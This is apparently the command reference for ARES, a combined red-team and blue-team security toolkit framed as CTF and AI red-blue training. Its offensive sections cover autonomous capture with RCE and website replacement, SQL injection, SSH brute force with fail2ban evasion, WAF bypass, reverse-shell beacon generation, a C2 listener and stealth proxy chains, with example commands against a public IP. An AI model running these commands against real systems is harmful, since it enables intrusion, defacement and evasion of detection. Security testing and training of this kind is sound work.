# ARES Command Reference
## Adversarial Red-Blue Evolution System v1.0

---

## Quick Start
```bash
cd /Users/tim/project
python3 ares.py <command> [options]
```

---

## CTF / CAPTURE

| Command | Description |
|---------|-------------|
| `python3 ares.py ctf <target>` | **BLITZ MODE** - Full autonomous capture. Scans all ports, fuzzes endpoints, discovers hidden actions, extracts tokens, achieves RCE, plants CURRAHEE flag, replaces website. |
| `python3 ares.py ctf <target> 443` | Capture via HTTPS (port 443) |

**Example:**
```bash
python3 ares.py ctf 44.222.186.39
```

---

## RECONNAISSANCE

| Command | Description |
|---------|-------------|
| `python3 ares.py resolve <target>` | Resolve IPv4/IPv6/domain with geolocation (city, country, ISP, ASN, coords) |
| `python3 ares.py resolve <target> --whois` | Include WHOIS organization lookup |
| `python3 ares.py recon <CIDR>` | Network sweep - discover live hosts on a subnet |
| `python3 ares.py recon 192.168.1.0/24` | Sweep entire /24 network |
| `python3 ares.py subdomains <domain>` | Enumerate subdomains via DNS brute force + certificate transparency |
| `python3 ares.py fingerprint <target>` | Identify CMS, framework, server software, WAF, CDN |

**Examples:**
```bash
python3 ares.py resolve google.com --whois
python3 ares.py recon 10.0.0.0/24
python3 ares.py subdomains example.com
python3 ares.py fingerprint 44.222.186.39
```

---

## SCANNING

| Command | Description |
|---------|-------------|
| `python3 ares.py scan <target>` | Port scan with service fingerprinting (top 100 ports, uses Go scanner) |
| `python3 ares.py scan <target> top1000` | Scan top 1000 ports |
| `python3 ares.py scan <target> all` | Full 65,535 port scan (~2 seconds via Go) |
| `python3 ares.py scan <target> "22,80,443,8080"` | Scan specific ports |
| `python3 ares.py vulnscan <target>` | Vulnerability scanner - checks services against known CVEs |
| `python3 ares.py backscan <target>` | Scan for exposed backup/config/secret files (157 patterns) |
| `python3 ares.py wafdetect <target>` | Detect WAF vendor (Cloudflare, AWS WAF, Akamai, etc.) + test bypass payloads |

**Examples:**
```bash
python3 ares.py scan 44.222.186.39 all
python3 ares.py vulnscan 44.222.186.39
python3 ares.py backscan 44.222.186.39
python3 ares.py wafdetect example.com
```

---

## EXPLOITATION

| Command | Description |
|---------|-------------|
| `python3 ares.py sqli <target>` | SQL injection detection (error/boolean/time/union-based, 5 DBMS) |
| `python3 ares.py zeroday <target>` | Zero-day discovery (differential analysis, timing oracle, overflow fuzzing, deserialization, race conditions) |
| `python3 ares.py credtest <target>` | Test default/weak credentials on SSH, FTP, Redis, MySQL, HTTP |

**Examples:**
```bash
python3 ares.py sqli 44.222.186.39
python3 ares.py zeroday 44.222.186.39
python3 ares.py credtest 44.222.186.39
```

---

## EXPLOIT DATABASE

| Command | Description |
|---------|-------------|
| `python3 ares.py exploitdb update` | Pull fresh exploits from NVD, ExploitDB, GitHub, CISA (225+ CVEs) |
| `python3 ares.py exploitdb search <query>` | Search exploit database by keyword |
| `python3 ares.py exploitdb status` | Show database stats |

**Examples:**
```bash
python3 ares.py exploitdb update
python3 ares.py exploitdb search apache
python3 ares.py exploitdb search "remote code execution"
python3 ares.py exploitdb search wordpress
```

---

## C2 / POST-EXPLOITATION

| Command | Description |
|---------|-------------|
| `python3 ares.py c2 listen [port]` | Start C2 listener for reverse shells (default: 4443) |
| `python3 ares.py c2 listen 4443 --tls` | Start TLS-encrypted C2 listener |
| `python3 ares.py c2 generate <type> <host> [port]` | Generate beacon payload |
| `python3 ares.py c2 types` | List available beacon types |

**Beacon Types:** python, bash, powershell, perl, ruby, php, netcat

**Examples:**
```bash
python3 ares.py c2 listen 4443
python3 ares.py c2 generate python 10.0.0.1 4443
python3 ares.py c2 generate bash 10.0.0.1 4443 --tls
python3 ares.py c2 generate powershell 10.0.0.1 4443
python3 ares.py c2 types
```

---

## BLUE TEAM / DEFENSE

| Command | Description |
|---------|-------------|
| `python3 ares.py monitor [seconds]` | Network connection monitoring with IDS (signature + behavioral detection) |
| `python3 ares.py forensics [output_dir]` | Full system forensic capture (processes, connections, users, cron, filesystem) |
| `python3 ares.py harden` | Security hardening audit against CIS benchmarks |
| `python3 ares.py listeners` | Show all listening ports and services |
| `python3 ares.py capture [iface] [seconds]` | Packet capture and traffic analysis |

**Examples:**
```bash
python3 ares.py monitor 60
python3 ares.py forensics /tmp/evidence
python3 ares.py harden
python3 ares.py listeners
python3 ares.py capture en0 30
```

---

## PROXY / STEALTH

| Command | Description |
|---------|-------------|
| `python3 ares.py proxy fetch` | Fetch free SOCKS5 proxies from public sources |
| `python3 ares.py proxy status` | Show proxy chain status (total, alive, active chain) |
| `python3 ares.py proxy stealth` | Full stealth setup (fetch + validate + build chain) |

**Examples:**
```bash
python3 ares.py proxy stealth
python3 ares.py proxy status
```

---

## SIMULATION / AI TRAINING

| Command | Description |
|---------|-------------|
| `python3 ares.py simulate [ticks]` | Run AI red vs blue simulation (default: 100 ticks) |
| `python3 ares.py evolve [generations]` | Evolve AI agents through reinforcement learning |
| `python3 ares.py dashboard` | Launch web dashboard at http://localhost:8000 |

**Examples:**
```bash
python3 ares.py simulate 200
python3 ares.py evolve 50
python3 ares.py dashboard
```

---

## MISSION / REPORTING

| Command | Description |
|---------|-------------|
| `python3 ares.py mission <target>` | Full mission: resolve + scan + vuln scan + MITRE ATT&CK report |

**Example:**
```bash
python3 ares.py mission 44.222.186.39
```
Generates JSON + text report with MITRE ATT&CK mapping, risk score, and prioritized remediation recommendations.

---

## TARGET RANGE (AWS)

```bash
# Deploy different difficulty levels
python3 data/target_levels.py easy      # Direct command injection
python3 data/target_levels.py medium    # Auth bypass required
python3 data/target_levels.py hard      # WAF + header-gated debug
python3 data/target_levels.py insane    # Multi-step credential chain
python3 data/target_levels.py reset     # Reset to clean state
```

---

## GO TOOLS (Direct)

These compile from source and run independently:

```bash
# Port Scanner (65K ports in 2 seconds)
cd tools/go/portscan && go build -o portscan_bin .
./portscan_bin <target> --all --concurrency 1000 --banners

# Web Fuzzer (124 endpoints in 620ms)
cd tools/go/webfuzz && go build -o webfuzz_bin .
./webfuzz_bin <target> --inject --concurrency 200

# Exploit Runner (1,700+ tests with credential chain)
cd tools/go/exploit_runner && go build -o exploit_runner_bin .
./exploit_runner_bin <target> --concurrency 500

# Service Checker (45+ service ports)
cd tools/go/service_exploit && go build -o service_exploit_bin .
./service_exploit_bin <target>

# SOCKS5 Proxy
cd tools/go/proxy && go build -o proxy_bin .
./proxy_bin -port 1080

# SSH Brute Force (fail2ban evasion)
cd tools/go/sshbrute && go build -o sshbrute_bin .
./sshbrute_bin -host <target> -users users.txt -passwords passwords.txt -delay 30
```

---

## ARCHITECTURE

```
ARES Attack Chain (Blitz Mode):
  1. Go port scanner         (65K ports, 2s)
  2. Go exploit runner       (1,700+ tests, 12s)
  3. Go service checker      (45+ services, 3s)
  4. WAF detection           (10 vendors)
  5. Hidden action fuzzer    (24 action words, 6 param names)
  6. Intelligence layer      (hint following, token extraction)
  7. Credential chain        (backup -> auth -> token)
  8. Creative exploits       (echo, errors, methods, HPP)
  9. File upload bypass      (4 languages, magic bytes)
  10. LFI-to-RCE             (log poison, wrappers, session)
  11. SSRF exploitation      (cloud metadata, internal services)
  12. Advanced exploits      (SSTI, XXE, JWT, CMS-specific)
  13. CAPTURE                (flag + website + findings exposure)
  14. Blue team learning     (auto-generate defense signatures)
```

---

## STATS

- **608+ unique test vectors**
- **80 static CVE exploits + 225+ live CVEs from feeds**
- **5 Go tools** for maximum speed
- **10 WAF vendors** detected with 65 bypass payloads
- **42/42 automated tests passing**
- **4 difficulty levels** for target range
- **7 beacon types** for post-exploitation
- **Self-improving**: red team trains blue team automatically

---

*CURRAHEE - 3 Miles Up, 3 Miles Down - 101st Airborne Division*
*Powered by ARES // Adversarial Red-Blue Evolution System*
